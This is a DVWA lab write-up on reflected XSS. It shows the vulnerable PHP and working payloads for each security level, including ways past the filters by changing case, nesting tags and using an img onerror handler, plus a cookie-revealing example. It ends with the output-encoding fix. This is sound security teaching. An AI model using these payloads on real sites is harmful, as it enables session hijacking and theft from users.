# XSS (Reflected) (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | XSS (Reflected) |
| **OWASP** | A03:2021 – Injection |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser |
| **You will learn** | How text from the address bar can run as a script |

## The idea

The page says "Hello" and whatever name you give it. If it drops your text into the page without encoding it, you can send HTML and JavaScript instead of a name, and the browser runs it. This is **Reflected XSS** — your input bounces straight back in the response, so an attacker delivers it with a crafted link.

Log in as `admin` / `password`, set the level in **DVWA Security**, then use the name box (or put `?name=...` in the address bar).

> `curl` can't run JavaScript, so below we check that the payload comes back **unescaped** — that is the proof it would run in a real browser.

## Low

The name is echoed with no checks:

```php
$html .= '<pre>Hello ' . $_GET[ 'name' ] . '</pre>';
```

Payload:

```
?name=<script>alert(1)</script>
```

Comes back word for word:

```
Hello <script>alert(1)</script>
```

The browser sees a real `<script>` tag and runs it.

## Medium

Medium deletes the exact text `<script>`, once, and only in lower case:

```php
$name = str_replace( '<script>', '', $_GET[ 'name' ] );
```

Two easy ways past it. **Change the case** (the filter only matches lower-case `<script>`):

```
?name=<ScRiPt>alert(1)</ScRiPt>
```

```
Hello <ScRiPt>alert(1)</ScRiPt>
```

Or **nest it** so the removal leaves a clean tag behind: `<scr<script>ipt>` → after `<script>` is deleted, `<script>` is what's left.

## High

High uses a regex that removes anything shaped like `s…c…r…i…p…t`, in any case:

```php
$name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $_GET[ 'name' ] );
```

So forget the word "script" — use a different tag that runs JavaScript on an event:

```
?name=<img src=x onerror=alert(1)>
```

```
Hello <img src=x onerror=alert(1)>
```

The image fails to load (`src=x`), which fires `onerror`, which runs your code. There is no `script` anywhere, so the filter sees nothing.

## The fix — Impossible

```php
$name = htmlspecialchars( $_GET[ 'name' ] );
```

`htmlspecialchars` turns `<` into `&lt;`, `>` into `&gt;` and `"` into `&quot;`. Now the browser shows your text as **text**, never as tags:

```
Hello &lt;script&gt;alert(1)&lt;/script&gt;
```

Encoding on output is the real fix for XSS. (Don't rely on the browser's old `X-XSS-Protection` — DVWA even turns it off with `header("X-XSS-Protection: 0")` to make the point.)

## Common mistakes

- **Trying to run JavaScript with `curl`.** It won't; check that the payload is reflected unescaped, and test the alert in a browser.
- **Only trying `<script>`.** At High you need an event handler like `onerror`, not a script tag.
- **Blocking input instead of encoding output.** Blacklists always miss a case. Encode on the way out.

## Practice

A real attack steals something, not `alert(1)`. In a lab, try `?name=<script>alert(document.cookie)</script>` at Low and watch your own session cookie pop up — that is what an attacker would send to a server they control.

---

[← XSS (DOM)](../xss-dom/README.md) | [All DVWA writeups](../README.md) | [XSS (Stored) →](../xss-stored/README.md)
